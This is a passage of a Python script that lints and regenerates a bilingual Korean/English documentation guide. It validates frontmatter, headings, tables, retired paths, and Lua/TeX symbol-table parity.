#!/usr/bin/env python3
"""Mechanical verifier, index/status generator, and positive/negative self-test suite for docs/guide (#12).

Enforces:
1. Chapter pair & line-based YAML frontmatter validity matching `klaw-tools` (ko/en 1:1 pairs,
   non-vacuous chapter count >= 21, required `glossary` pair >= 73 terms across 4 sections,
   strict `YYYY-MM-DD` ISO date, 7..40-char hex `basis_commit`, ancestor check in git history,
   and literal parseability of the frontmatter example in `docs/guide/MAINTAINING.md`).
2. Byte-exact sync of `docs/guide/index.json`, `docs/guide/README.md` main TOC
   (compatible with `klaw-tools guide-check`), and per-language measured section-count status table,
   plus explicit English concise-edition disclosure in `docs/guide/README.md`.
3. Heading hierarchy & uniqueness: starts with `# <title>`, >= 1 `##` heading per chapter,
   no skipped heading levels, and zero duplicate heading slugs per chapter.
4. Markdown table column-count integrity across `README.md`, `MAINTAINING.md`, and all chapters.
5. Glossary table row parity between `ko/90-glossary.md` and `en/90-glossary.md`.
6. Zero retired Python / legacy `rust/<crate>` paths across active guide chapters, tools, and
   `docs/guide/index.json` (except the two explicitly recorded `UPSTREAM_KLAW_TOOLS_LOCKED_INDEX_FIELDS`
   locked for byte compatibility with `klaw-lean4` `crates/klaw-tools/src/guide_check.rs`, INV-09).
7. Exact 1:1 code-point interval parity between `docs/guide/tools/codeblock.lua` (`SYM_SINGLE` +
   `SYM_RANGES`) and `docs/guide/tools/header.tex` (`\\XeTeXcharclass`), pinned 40-hex commit SHAs
   without moving branches or silent fallbacks in `.github/workflows/guide-pdf.yml` (single top-level
   definition per `KLAW_*_REV`, no job/step env override, no `rev` reassignment, exact TeX loop step),
   SHA-pinned actions across every workflow file (INV-08), built-in fixture-based positive/negative
   Markdown self-tests (INV-03/INV-10), and optional `--test-pdf` positive/negative pandoc + XeLaTeX
   regression tests.
"""

from __future__ import annotations

import argparse
import datetime as dt
import hashlib
import json
import os
import pathlib
import re
import shutil
import stat
import subprocess
import sys
import tempfile
from collections import Counter
from typing import Any

LANGS = ("ko", "en")
MIN_CHAPTER_PAIRS = 21
MIN_GLOSSARY_SECTIONS = 4
MIN_GLOSSARY_TERMS = 73

TOC_START = "<!-- guide-toc:start -->"
TOC_END = "<!-- guide-toc:end -->"
STATUS_START = "<!-- guide-lang-status:start -->"
STATUS_END = "<!-- guide-lang-status:end -->"

CHAPTER_FILE_RE = re.compile(r"^(\d{2})-([a-z0-9-]+)\.md$")
ISO_DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}$")
HEX_COMMIT_RE = re.compile(r"^[0-9a-f]{7,40}$")
FULL_SHA_RE = re.compile(r"^[0-9a-f]{40}$")
# Structural SHA-256 pins over codeblock.lua / header.tex with only their declarative symbol data
# tables/lines masked. Any change outside those data entries requires updating the pin after review.
LUA_STRUCTURE_SHA256 = "2cbe68bd47a8b5622b8548efa432282722f47a092ee3963c35db13e0f0760761"
TEX_STRUCTURE_SHA256 = "51a4ac7a62ac630e307cd54d926d9e3ba5c3e42f7a36d9da363b496f84208243"
FM_ITEM_RE = re.compile(r"^\s+-\s+(.*)$")
FM_KV_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*):\s*(.*)$")
FENCE_RE = re.compile(r"^(\s*)(`{3,}|~{3,})(.*)$")
HEADING_RE = re.compile(r"^(#{1,6})\s+(.*)$")


def _writable_remove(func: Any, path: str, exc: Any = None) -> None:
    """shutil.rmtree error hook that clears read-only bits (Windows `.git/objects` 0444)."""
    for target in (path, os.path.dirname(path)):
        if not target:
            continue
        try:
            os.chmod(target, os.stat(target).st_mode | stat.S_IRWXU)
        except OSError:
            pass
    func(path)


def remove_tree(path: pathlib.Path) -> None:
    """Remove a directory tree, including read-only files/dirs, on POSIX and Windows."""
    if not os.path.lexists(path):
        return
    if sys.version_info >= (3, 12):
        shutil.rmtree(path, onexc=_writable_remove)
    else:
        shutil.rmtree(path, onerror=_writable_remove)


class _SafeTemporaryDirectory(tempfile.TemporaryDirectory):
    """TemporaryDirectory whose cleanup tolerates read-only git object files on Windows."""

    def cleanup(self) -> None:
        self._finalizer.detach()
        remove_tree(pathlib.Path(self.name))


# Exact cross-repo byte-compatibility exclusion for `klaw-lean4` (`crates/klaw-tools/src/guide_check.rs::build_index`).
# Any retired path outside these two exact JSON field paths in `docs/guide/index.json` is rejected.
UPSTREAM_KLAW_TOOLS_LOCKED_INDEX_FIELDS: dict[str, str] = {
    "how_to_use[2]": "그다음 rust/target/release/klaw-tools guide-check --write 를 돌린다. PDF 는 CI(guide-pdf)가 산출물로 만든다.",
    "pdf_build_cmd": "rust/target/release/klaw-tools guide-build",
}

RETIRED_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("retired ksem/ path", re.compile(r"\bksem/[A-Za-z0-9_./*-]+")),
    ("retired compiler/ path", re.compile(r"\bcompiler/[A-Za-z0-9_./*-]*")),
    ("retired _ksem_fast.c reference", re.compile(r"\b_ksem_fast\.c\b")),
    ("retired requirements.txt reference", re.compile(r"\brequirements\.txt\b")),
    ("retired legacy rust/ crate path", re.compile(r"\brust/(?:klaw-|ksem-|target/)[A-Za-z0-9_./-]*")),
    ("retired .github/REVIEW_TEMPLATE.md path", re.compile(r"\.github/REVIEW_TEMPLATE\.md\b")),
    ("retired docs/reading/ path", re.compile(r"\bdocs/reading/[A-Za-z0-9_./-]*")),
    ("retired .py module reference", re.compile(r"\b[A-Za-z0-9_./-]+\.py\b")),
]

OUTDATED_CORPUS_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("stale 29,508 integrated-corpus count", re.compile(r"\b29,508\b")),
    ("stale 206,505 roundtrip numerator", re.compile(r"\b206,505\b")),
    ("stale 99.997% roundtrip rate", re.compile(r"\b99\.997%")),
    ("stale 1,094,334 valid-citation count", re.compile(r"\b1,094,334\b")),
    ("stale 1,120,712 citation denominator", re.compile(r"\b1,120,712\b")),
    ("stale 345,878 audited-declaration count", re.compile(r"\b345,878\b")),
    ("stale 96.63% IR rate", re.compile(r"\b96\.63%")),
    ("stale 96.75% IR rate", re.compile(r"\b96\.75%")),
    ("stale 2,068 closed-pair count", re.compile(r"\b2,068\b")),
    ("stale 2,595,472 IR numerator", re.compile(r"\b2,595,472\b")),
    ("stale 2,686,015 IR denominator", re.compile(r"\b2,686,015\b")),
    ("stale 3.37% unparsed rate", re.compile(r"\b3\.37%")),
]


def unquote_scalar(raw: str) -> str:
    v = raw.strip()
    if len(v) >= 2 and ((v[0] == '"' and v[-1] == '"') or (v[0] == "'" and v[-1] == "'")):
        return v[1:-1]
    return v


def is_fm_delim(line: str) -> bool:
    return line.rstrip(" \t\r") == "---"


def parse_frontmatter_text(text: str, rel: str, errors: list[str]) -> tuple[dict[str, Any], str, int]:
    if text.startswith("\ufeff"):
        text = text[1:]
    text = text.replace("\r\n", "\n")
    lines = text.split("\n")
    if not lines or not is_fm_delim(lines[0]):
        errors.append(f"{rel}: missing opening YAML frontmatter '---'")
        return {}, text, 1
    end_idx = None
    for i in range(1, len(lines)):
        if is_fm_delim(lines[i]):
            end_idx = i
            break
    if end_idx is None:
        errors.append(f"{rel}: missing closing YAML frontmatter '---'")
        return {}, text, 1

    fm: dict[str, Any] = {}
    cur_list_key: str | None = None
    list_keys = {"sources", "keywords"}
    scalar_keys = {"id", "order", "lang", "title", "summary", "updated", "basis_commit"}

    for lineno, raw in enumerate(lines[1:end_idx], start=2):
        stripped = raw.strip()
        if not stripped or stripped.startswith("#"):
            continue
        m_item = FM_ITEM_RE.match(raw)
        if m_item:
            if cur_list_key is None:
                errors.append(f"{rel}:{lineno}: list item outside list field")
                continue
            item_raw = m_item.group(1).strip()
            is_quoted_item = len(item_raw) >= 2 and (
                (item_raw[0] == '"' and item_raw[-1] == '"')
                or (item_raw[0] == "'" and item_raw[-1] == "'")
            )
            item = unquote_scalar(item_raw)
            if not item:
                errors.append(f"{rel}:{lineno}: empty list item in {cur_list_key}")
                continue
            # Mirror the scalar rule: a quoted item keeps `#` as literal content,
            # while an unquoted ` #` is an inline YAML comment rejected by the subset.
            if not is_quoted_item and (
                item_raw.startswith("#") or re.search(r"[ \t]#(?:[ \t]|$)", item_raw) is not None
            ):
                errors.append(f"{rel}:{lineno}: inline YAML comments are not supported in frontmatter ({raw!r})")
                continue
            fm[cur_list_key].append(item)
            continue
        m_kv = FM_KV_RE.match(raw)
        if not m_kv:
            errors.append(f"{rel}:{lineno}: malformed frontmatter line {raw!r}")
            continue
        key = m_kv.group(1)
        val_raw = m_kv.group(2).strip()
        if key in fm:
            errors.append(f"{rel}:{lineno}: duplicate frontmatter key {key!r}")
            continue
        if key in list_keys:
            if val_raw:
                errors.append(f"{rel}:{lineno}: list key {key!r} must not have inline value or inline comment ({val_raw!r})")
            fm[key] = []
            cur_list_key = key
        elif key in scalar_keys:
            cur_list_key = None
            is_quoted = len(val_raw) >= 2 and (
                (val_raw[0] == '"' and val_raw[-1] == '"') or (val_raw[0] == "'" and val_raw[-1] == "'")
            )
            # Inline comment means whitespace + '#' + (whitespace|end). A '#word'
            # token such as `#audit_axioms` in title/summary is content, not a
            # comment; `summary: foo # comment` is rejected for every key.
            has_inline_comment = (
                val_raw.startswith("#")
                or re.search(r"[ \t]#(?:[ \t]|$)", val_raw) is not None
            )
            if not is_quoted and has_inline_comment:
                errors.append(
                    f"{rel}:{lineno}: unquoted inline `#` comment in `{key}` is forbidden by klaw-tools subset ({val_raw!r})"
                )
            fm[key] = unquote_scalar(val_raw)
        else:
            cur_list_key = None
            errors.append(f"{rel}:{lineno}: unknown frontmatter key {key!r}")

    for req in sorted(scalar_keys | list_keys):
        if req not in fm:
            errors.append(f"{rel}: missing required frontmatter key {req!r}")

    body = "\n".join(lines[end_idx + 1 :])
    return fm, body, end_idx + 2


def parse_frontmatter(path: pathlib.Path, rel: str, errors: list[str]) -> tuple[dict[str, Any], str, int]:
    return parse_frontmatter_text(path.read_text(encoding="utf-8"), rel, errors)


def validate_strict_iso_date(val: str) -> bool:
    if not ISO_DATE_RE.fullmatch(val):
        return False
    try:
        dt.date.fromisoformat(val)
        return True
    except ValueError:
        return False


def validate_norm_source_path(src: str) -> str | None:
    if not src or src.startswith("/") or src.endswith("/") or "\\" in src:
        return "must be a normalized repo-relative POSIX path without leading/trailing slash"
    parts = src.split("/")
    if any(p in ("", ".", "..") for p in parts):
        return "contains empty, '.', or '..' path segment"
    return None


def slugify_heading(title: str) -> str:
    s = re.sub(r"`([^`]*)`", r"\1", title)
    s = re.sub(r"\[([^\]]+)\]\([^)]+\)", r"\1", s)
    s = s.strip().lower()
    s = re.sub(r"[^\w\s-]", "", s, flags=re.UNICODE)
    s = re.sub(r"\s+", "-", s).strip("-")
    return s


def mask_inline_code(line: str) -> str:
    out = list(line)
    i = 0
    n = len(line)
    while i < n:
        if line[i] == "`":
            start = i
            while i < n and line[i] == "`":
                i += 1
            ticks = i - start
            k = i
            closed = None
            while k < n:
                if line[k] == "`":
                    cs = k
                    while k < n and line[k] == "`":
                        k += 1
                    if k - cs == ticks:
                        closed = k
                        break
                else:
                    k += 1
            if closed is not None:
                for pos in range(start, closed):
                    out[pos] = " "
                i = closed
                continue
        i += 1
    return "".join(out)


def count_table_cols(line: str) -> int | None:
    s = line.strip()
    if not s.startswith("|") or not s.endswith("|") or len(s) < 3:
        return None
    masked = mask_inline_code(s)
    inner = masked[1:-1]
    cols = 1
    i = 0
    while i < len(inner):
        if inner[i] == "\\" and i + 1 < len(inner):
            i += 2
            continue
        if inner[i] == "|":
            cols += 1
        i += 1
    return cols


def is_separator_row(line: str) -> bool:
    s = line.strip()
    if not (s.startswith("|") and s.endswith("|")):
        return False
    cells = [c.strip() for c in s[1:-1].split("|")]
    return bool(cells) and all(bool(re.match(r"^:?-{3,}:?$", c)) for c in cells)


def check_markdown_body(
    rel: str,
    body: str,
    body_start_line: int,
    expected_title: str | None,
    root: pathlib.Path,
    errors: list[str],
) -> tuple[int, list[int]]:
    lines = body.split("\n")
    in_fence = False
    fence_char = ""
    fence_len = 0

    headings: list[tuple[int, int, str]] = []
    table_start_cols: int | None = None
    table_start_line = 0
    section_table_rows: list[int] = []
    cur_table_data_rows = 0

    for offset, raw in enumerate(lines):
        lineno = body_start_line + offset
        stripped = raw.lstrip()
        if stripped.startswith(">"):
            stripped_bq = stripped.lstrip("> ")
        else:
            stripped_bq = raw

        m_fence = FENCE_RE.match(stripped_bq)
        if m_fence:
            ch = m_fence.group(2)[0]
            cnt = len(m_fence.group(2))
            rest = m_fence.group(3).strip()
            if not in_fence:
                in_fence = True
                fence_char = ch
                fence_len = cnt
            elif ch == fence_char and cnt >= fence_len and rest == "":
                in_fence = False
            continue

        for label, pat in RETIRED_PATTERNS:
            for m in pat.finditer(raw):
                matched = m.group(0)
                if matched.endswith(".py") and (root / matched).is_file():
                    continue
                errors.append(f"{rel}:{lineno}: {label} `{matched}`")

        for label, pat in OUTDATED_CORPUS_PATTERNS:
            if pat.search(raw):
                errors.append(f"{rel}:{lineno}: {label}")

        if in_fence:
            continue

        cols = count_table_cols(raw)
        if cols is not None:
            if table_start_cols is None:
                table_start_cols = cols
                table_start_line = lineno
                cur_table_data_rows = 0
            else:
                if cols != table_start_cols:
                    errors.append(
                        f"{rel}:{lineno}: table row has {cols} columns, expected {table_start_cols} (table at L{table_start_line})"
                    )
                if not is_separator_row(raw):
                    cur_table_data_rows += 1
        else:
            if table_start_cols is not None:
                section_table_rows.append(cur_table_data_rows)
                table_start_cols = None
                cur_table_data_rows = 0

        m_head = HEADING_RE.match(raw)
        if m_head:
            lvl = len(m_head.group(1))
            htitle = m_head.group(2).strip()
            headings.append((lineno, lvl, htitle))

    if table_start_cols is not None:
        section_table_rows.append(cur_table_data_rows)

    if in_fence:
        errors.append(f"{rel}: unclosed code fence")

    h2_count = sum(1 for _, lvl, _ in headings if lvl == 2)

    if expected_title is not None:
        if not headings:
            errors.append(f"{rel}: missing `# <title>` heading")
            return h2_count, section_table_rows
        first_line, first_lvl, first_title = headings[0]
        if first_lvl != 1 or first_title != expected_title:
            errors.append(
                f"{rel}:{first_line}: first heading `# {first_title}` does not match frontmatter title `{expected_title}`"
            )
        for lineno, lvl, htitle in headings[1:]:
            if lvl == 1:
                errors.append(f"{rel}:{lineno}: extra H1 heading `# {htitle}` inside chapter body")
        if h2_count == 0:
            errors.append(f"{rel}: chapter has 0 `##` section headings")

    prev_lvl = 0
    seen_slugs: dict[str, int] = {}
    for lineno, lvl, htitle in headings:
        if prev_lvl and lvl > prev_lvl + 1:
            errors.append(f"{rel}:{lineno}: skipped heading level H{prev_lvl} -> H{lvl} (`{htitle}`)")
        prev_lvl = lvl
        slug = slugify_heading(htitle)
        if not slug:
            errors.append(f"{rel}:{lineno}: empty heading slug for `{htitle}`")
        elif slug in seen_slugs:
            errors.append(
                f"{rel}:{lineno}: duplicate heading anchor `{slug}` (`{htitle}`, first at L{seen_slugs[slug]})"
            )
        else:
            seen_slugs[slug] = lineno

    return h2_count, section_table_rows


def check_maintaining_frontmatter_example(maint_raw: str, errors: list[str]) -> None:
    m = re.search(r"```yaml\n(---\n.*?---\n)```", maint_raw, flags=re.DOTALL)
    if not m:
        errors.append("docs/guide/MAINTAINING.md: missing ```yaml frontmatter example block in section 1")
        return
    sample_errors: list[str] = []
    fm, _, _ = parse_frontmatter_text(m.group(1).rstrip("\n"), "docs/guide/MAINTAINING.md(example)", sample_errors)
    for e in sample_errors:
        errors.append(f"docs/guide/MAINTAINING.md frontmatter example invalid: {e}")
    if fm and not validate_strict_iso_date(str(fm.get("updated", ""))):
        errors.append("docs/guide/MAINTAINING.md frontmatter example has non-YYYY-MM-DD `updated`")


def audit_index_json_retired_paths(index_obj: Any, root: pathlib.Path, errors: list[str], path_prefix: str = "") -> None:
    if isinstance(index_obj, dict):
        for k, v in index_obj.items():
            sub = f"{path_prefix}.{k}" if path_prefix else str(k)
            audit_index_json_retired_paths(v, root, errors, sub)
    elif isinstance(index_obj, list):
        for idx, v in enumerate(index_obj):
            sub = f"{path_prefix}[{idx}]"
            audit_index_json_retired_paths(v, root, errors, sub)
    elif isinstance(index_obj, str):
        if UPSTREAM_KLAW_TOOLS_LOCKED_INDEX_FIELDS.get(path_prefix) == index_obj:
            return
        for label, pat in RETIRED_PATTERNS:
            for m in pat.finditer(index_obj):
                matched = m.group(0)
                if matched.endswith(".py") and (root / matched).is_file():
                    continue
                errors.append(f"docs/guide/index.json:{path_prefix}: {label} `{matched}`")


def sort_json_keys(v: Any) -> Any:
    if isinstance(v, dict):
        return {k: sort_json_keys(v[k]) for k in sorted(v.keys())}
    if isinstance(v, list):
        return [sort_json_keys(x) for x in v]
    return v


def escape_cell(s: str) -> str:
    out: list[str] = []
    for ch in s:
        if ch == "\\":
            out.append("\\\\")
        elif ch == "|":
            out.append("\\|")
        elif ch == "[":
            out.append("\\[")
        elif ch == "]":
            out.append("\\]")
        elif ch == "<":
            out.append("&lt;")
        elif ch == ">":
            out.append("&gt;")
        elif ch == "&":
            out.append("&amp;")
        elif ch in ("\n", "\r"):
            out.append(" ")
        else:
            out.append(ch)
    return "".join(out)


def build_index(chapters_by_lang: dict[str, list[dict[str, Any]]]) -> dict[str, Any]:
    ko_map = {c["id"]: c for c in chapters_by_lang["ko"]}
    en_map = {c["id"]: c for c in chapters_by_lang["en"]}
    paired = sorted(ko_map.values(), key=lambda c: (c["order"], c["id"]))

    out_chapters: list[dict[str, Any]] = []
    rev: dict[str, set[str]] = {}
    for ko in paired:
        cid = ko["id"]
        en = en_map[cid]
        for s in ko["sources"]:
            rev.setdefault(s, set()).add(cid)
        out_chapters.append(
            {
                "id": cid,
                "order": ko["order"],
                "files": {"ko": ko["rel"], "en": en["rel"]},
                "title": {"ko": ko["title"], "en": en["title"]},
                "summary": {"ko": ko["summary"], "en": en["summary"]},
                "updated": {"ko": ko["updated"], "en": en["updated"]},
                "basis_commit": {"ko": ko["basis_commit"], "en": en["basis_commit"]},
                "sources": sorted(ko["sources"]),
                "keywords": {"ko": ko["keywords"], "en": en["keywords"]},
            }
        )

    s2c = {k: sorted(v) for k, v in sorted(rev.items())}
    raw = {
        "schema": 1,
        "about": "docs/guide 장(章) 색인. klaw-tools guide-check --write 가 각 장의 머리말에서 만든다. 손으로 고치지 말 것.",
        "how_to_use": [
            "소스 파일을 바꿨으면 source_to_chapters 에서 그 파일을 찾아 해당 장을 다시 읽고 고친다.",
            "장을 고쳤으면 머리말의 updated·basis_commit 을 고치고 CHANGELOG.md 에 한 줄 남긴다.",
            UPSTREAM_KLAW_TOOLS_LOCKED_INDEX_FIELDS["how_to_use[2]"],
        ],
        "pdf_artifact": "GitHub Actions (guide-pdf)",
        "pdf_build_cmd": UPSTREAM_KLAW_TOOLS_LOCKED_INDEX_FIELDS["pdf_build_cmd"],
        "chapters": out_chapters,
        "source_to_chapters": s2c,
    }
    return sort_json_keys(raw)


def build_toc(index: dict[str, Any]) -> str:
    rows = [
        "| # | 장 (한국어) | Chapter (English) | 갱신 / Updated |",
        "|---|---|---|---|",
    ]
    for c in index["chapters"]:
        order = c["order"]
        ko_rel = c["files"]["ko"].removeprefix("docs/guide/")
        en_rel = c["files"]["en"].removeprefix("docs/guide/")
        t_ko = escape_cell(c["title"]["ko"])
        t_en = escape_cell(c["title"]["en"])
        upd = c["updated"]["ko"]
        rows.append(f"| {order:02d} | [{t_ko}]({ko_rel}) | [{t_en}]({en_rel}) | {upd} |")
    return "\n".join(rows)


def build_lang_status_table(chapters_by_lang: dict[str, list[dict[str, Any]]]) -> str:
    ko_map = {c["id"]: c for c in chapters_by_lang["ko"]}
    en_map = {c["id"]: c for c in chapters_by_lang["en"]}
    paired = sorted(ko_map.values(), key=lambda c: (c["order"], c["id"]))
    rows = [
        "| # | 장 ID | 한국어 갱신 (`basis_commit`) | English Updated (`basis_commit`) | 절 수 (`##` ko / en) | 절 수 대조 (en/ko) |",
        "|---|---|---|---|---|---|",
    ]
    for ko in paired:
        cid = ko["id"]
        en = en_map[cid]
        ko_h2 = ko["h2"]
        en_h2 = en["h2"]
        if en_h2 == ko_h2:
            scope = f"절 수 동일 ({en_h2}/{ko_h2}절)"
        elif en_h2 < ko_h2:
            scope = f"핵심 요약 ({en_h2}/{ko_h2}절)"
        else:
            scope = f"영문 확장 ({en_h2}/{ko_h2}절)"
        rows.append(
            f"| {ko['order']:02d} | `{cid}` | {ko['updated']} (`{ko['basis_commit']}`) | {en['updated']} (`{en['basis_commit']}`) | {ko_h2} / {en_h2} | {scope} |"
        )
    return "\n".join(rows)


def replace_marker_block(
    text: str, start_marker: str, end_marker: str, payload: str, errors: list[str], label: str
) -> str:
    s_cnt = text.count(start_marker)
    e_cnt = text.count(end_marker)
    if s_cnt != 1 or e_cnt != 1:
        errors.append(
            f"docs/guide/README.md: expected exactly one {label} marker pair ({start_marker} .. {end_marker})"
        )
        return text
    s_idx = text.index(start_marker) + len(start_marker)
    e_idx = text.index(end_marker)
    if s_idx > e_idx:
        errors.append(f"docs/guide/README.md: {label} markers out of order")
        return text
    return text[:s_idx] + "\n" + payload + "\n" + text[e_idx:]


def normalize_intervals(raw_intervals: list[tuple[int, int]]) -> list[tuple[int, int]]:
    if not raw_intervals:
        return []
    ordered = sorted(raw_intervals)
    merged: list[tuple[int, int]] = [ordered[0]]
    for lo, hi in ordered[1:]:
        prev_lo, prev_hi = merged[-1]
        if lo <= prev_hi + 1:
            merged[-1] = (prev_lo, max(prev_hi, hi))
        else:
            merged.append((lo, hi))
    return merged


def expand_intervals(intervals: list[tuple[int, int]]) -> set[int]:
    pts: set[int] = set()
    for lo, hi in intervals:
        pts.update(range(lo, hi + 1))
    return pts


def _lua_long_bracket_open(text: str, i: int) -> tuple[int, int] | None:
    """Return (level, opener_length) if `text[i:]` opens a Lua long bracket `[=*[`."""
    if i >= len(text) or text[i] != "[":
        return None
    j = i + 1
    while j < len(text) and text[j] == "=":
        j += 1
    if j < len(text) and text[j] == "[":
        return j - i - 1, j - i + 1
    return None


def _lua_long_bracket_end(text: str, start: int, level: int) -> int:
    """Return the offset just past the matching `]=^k]` closer (or len(text) if unclosed)."""
    closer = "]" + "=" * level + "]"
    found = text.find(closer, start)
    return len(text) if found == -1 else found + len(closer)


def _strip_lua_comments_strings(lua: str) -> str:
    """Blank out Lua comments and string literals, preserving offsets/newlines.

    Occurrence accounting for the symbol tables must see code only: a mention
    in a comment is not a reference, and a reference cannot hide in a string
    that is later loaded (dynamic loading is forbidden below). Level-k long
    brackets (`--[=[ ... ]=]`, `[=[ ... ]=]`) are Lua's block comment/string
    syntax and are handled with the matching equal-sign count (INV-03/INV-10).
    """
    out = list(lua)
    i, n = 0, len(lua)
    while i < n:
        if lua.startswith("--", i) and (lb := _lua_long_bracket_open(lua, i + 2)) is not None:
            start = i
            i = _lua_long_bracket_end(lua, i + 2 + lb[1], lb[0])
            for j in range(start, i):
                if out[j] != "\n":
                    out[j] = " "
        elif lua.startswith("--", i):
            start = i
            i = lua.find("\n", i)
            i = n if i == -1 else i
            for j in range(start, i):
                out[j] = " "
        elif (lb := _lua_long_bracket_open(lua, i)) is not None:
            start = i
            i = _lua_long_bracket_end(lua, i + lb[1], lb[0])
            for j in range(start, i):
                if out[j] != "\n":
                    out[j] = " "
        elif lua[i] in "\"'":
            quote = lua[i]
            start = i
            i += 1
            while i < n and lua[i] != quote:
                i += 2 if lua[i] == "\\" else 1
            i = min(i + 1, n)
            for j in range(start, i):
                if out[j] != "\n":
                    out[j] = " "
        else:
            i += 1
    return "".join(out)


def _strip_lua_comments(lua: str) -> str:
    """Blank out Lua comments while keeping string literals intact, preserving offsets.

    The structural routing whitelist needs the literal values in classification
    lines (`c = "sym"`, `cls == "han"`), unlike `_strip_lua_comments_strings`
    which blanks strings for occurrence accounting. Level-k long bracket
    comments (`--[=[ ... ]=]`) are blanked and long-bracket strings kept.
    """
    out = list(lua)
    i, n = 0, len(lua)
    while i < n:
        if lua.startswith("--", i) and (lb := _lua_long_bracket_open(lua, i + 2)) is not None:
            start = i
            i = _lua_long_bracket_end(lua, i + 2 + lb[1], lb[0])
            for j in range(start, i):
                if out[j] != "\n":
                    out[j] = " "
        elif lua.startswith("--", i):
            start = i
            i = lua.find("\n", i)
            i = n if i == -1 else i
            for j in range(start, i):
                if out[j] != "\n":
                    out[j] = " "
        elif (lb := _lua_long_bracket_open(lua, i)) is not None:
            i = _lua_long_bracket_end(lua, i + lb[1], lb[0])
        elif lua[i] in "\"'":
            quote = lua[i]
            i += 1
            while i < n and lua[i] != quote:
                i += 2 if lua[i] == "\\" else 1
            i = min(i + 1, n)
        else:
            i += 1
    return "".join(out)


def _canonical_lua_structure(lua: str) -> str:
    """Return codeblock.lua with only the declarative SYM_SINGLE/SYM_RANGES bodies masked.

    The table bodies are validated separately as pure data entries; hashing this
    canonical form pins every other token (routing, tex_escape map, BREAK_AFTER,
    function bodies, assignments, multiline constructs, comments) to one reviewed
    template, so line-oriented blacklists cannot be bypassed (INV-03/INV-10).
    """
    text = lua.replace("\r\n", "\n")
    spans: list[tuple[int, int, str]] = []
    for marker, pat in (
        ("<SYM_SINGLE_DATA>", r"local\s+SYM_SINGLE\s*=\s*\{(.*?)\}"),
        ("<SYM_RANGES_DATA>", r"local\s+SYM_RANGES\s*=\s*\{(.*?)\n\}"),
    ):
        matches = list(re.finditer(pat, text, flags=re.DOTALL))
        if len(matches) == 1:
            m = matches[0]
            spans.append((m.start(1), m.end(1), marker))
    for start, end, marker in sorted(spans, reverse=True):
        text = text[:start] + marker + text[end:]
    return text


def _validate_lua_table_body(body: str, entry_pattern: str, label: str, errors: list[str]) -> None:
    # `body` must already be comment/string-stripped (`_strip_lua_comments_strings`, Lua-aware):
    # a comment inside the table (`-- [0x2B50] = true`) is blanked before both entry parsing
    # and validation, so it can neither smuggle an entry past validation nor count as a
    # routed code point (INV-03/INV-10). Scanned linearly (no nested-quantifier regex)
    # so an invalid body fails fast instead of backtracking exponentially.
    entry_re = re.compile(entry_pattern)
    pos, n = 0, len(body)
    valid = True
    while True:
        while pos < n and body[pos].isspace():
            pos += 1
        if pos >= n:
            break
        em = entry_re.match(body, pos)
        if not em or em.end() == pos:
            valid = False
            break
        pos = em.end()
        while pos < n and body[pos].isspace():
            pos += 1
        if pos < n and body[pos] == ",":
            pos += 1
    if not valid:
        errors.append(
            f"docs/guide/tools/codeblock.lua: `{label}` body may contain only pinned declarative "
            "data entries (no expressions, calls, or executable tokens)"
        )


def _canonical_tex_structure(header: str) -> str:
    """Return header.tex with only the canonical per-code-point routing data lines masked.

    Every other byte is pinned by SHA-256, so macro redefinitions (`\\gsym`,
    `\\guidesymfont`, `\\XeTeXinterchartokenstate`, `\\catcode`, ...) cannot alter
    actual typesetting while the parity set stays equal (INV-03/INV-10).
    """
    text = header.replace("\r\n", "\n")
    loop_line_re = re.compile(
        r'^\s*\\@tempcnta\s*=\s*"[0-9A-Fa-f]+\s+\\loop\s+'
        r"\\XeTeXcharclass\\@tempcnta=\\guidesymclass\s+"
        r'\\ifnum\\@tempcnta<"[0-9A-Fa-f]+\s+'
        r"\\advance\\@tempcnta by 1\s+\\repeat\s*$"
    )
    # TeX reads `"...` as hex but unquoted digits as decimal: only the explicit hex-quoted
    # form is masked as a routing data line, so an unquoted decimal form (`\XeTeXcharclass11088`)
    # stays in the structural hash and is rejected by the occurrence accounting (INV-03/INV-10).
    single_line_re = re.compile(r'^\s*\\XeTeXcharclass\s*"[0-9A-Fa-f]+\s*=\s*\\guidesymclass\s*$')
    out: list[str] = []
    for line in text.split("\n"):
        # Symbol data lines are validated by the canonical parsers/parity check and
        # dropped from the structural hash, so adding/removing legitimate routing
        # entries does not alter the pinned skeleton while any other token does.
        if loop_line_re.match(line) or single_line_re.match(line):
            continue
        out.append(line)
    return "\n".join(out)


def _lua_helper_intervals(code: str, name: str, errors: list[str]) -> list[tuple[int, int]]:
    """Parse a classification helper as a pure disjunction of hex ranges.

    The helper body may contain nothing but `return`, parentheses, `or`, the
    range comparisons themselves, and (for `is_cjk_font`) one delegation to
    `is_halfwidth_cjk(cp)`. Any other token -- an ad-hoc code point, a call
    to another helper, a decimal comparison -- is rejected, so the helper
    cannot silently change `is_sym` semantics (INV-03/INV-10).
    """
    defs = len(re.findall(rf"function\s+{name}\b", code))
    if defs != 1:
        errors.append(
            f"docs/guide/tools/codeblock.lua: `{name}` must be defined exactly once (found {defs})"
        )
        return []
    if re.search(rf"(?<![A-Za-z0-9_]){name}\s*=(?!=)", code):
        errors.append(f"docs/guide/tools/codeblock.lua: `{name}` must not be reassigned")
    m = re.search(rf"local\s+function\s+{name}\s*\(cp\)(.*?)^end", code, flags=re.DOTALL | re.MULTILINE)
    if not m:
        errors.append(f"docs/guide/tools/codeblock.lua: missing `local function {name}(cp)`")
        return []
    body = m.group(1)
    intervals = [
        (int(lo, 16), int(hi, 16))
        for lo, hi in re.findall(r"cp\s*>=\s*0x([0-9A-Fa-f]+)\s+and\s+cp\s*<=\s*0x([0-9A-Fa-f]+)", body)
    ]
    residue = re.sub(r"cp\s*>=\s*0x[0-9A-Fa-f]+\s+and\s+cp\s*<=\s*0x[0-9A-Fa-f]+", " ", body)
    if name == "is_cjk_font":
        residue = residue.replace("is_halfwidth_cjk(cp)", " ")
    residue = re.sub(r"\b(?:return|or)\b|[()\s]", "", residue)
    if residue or not intervals:
        errors.append(
            f"docs/guide/tools/codeblock.lua: `{name}(cp)` must be a pure disjunction of "
            f"`cp >= 0x.... and cp <= 0x....` ranges (residue {residue[:40]!r})"
        )
    return intervals


def parse_lua_sym_intervals(lua: str, errors: list[str]) -> list[tuple[int, int]]:
    intervals: list[tuple[int, int]] = []
    # Blank comments and string literals (Lua-aware, offsets preserved) before the tables are
    # extracted: an entry-looking comment (`-- [0x2B50] = true`) is neither counted as a routed
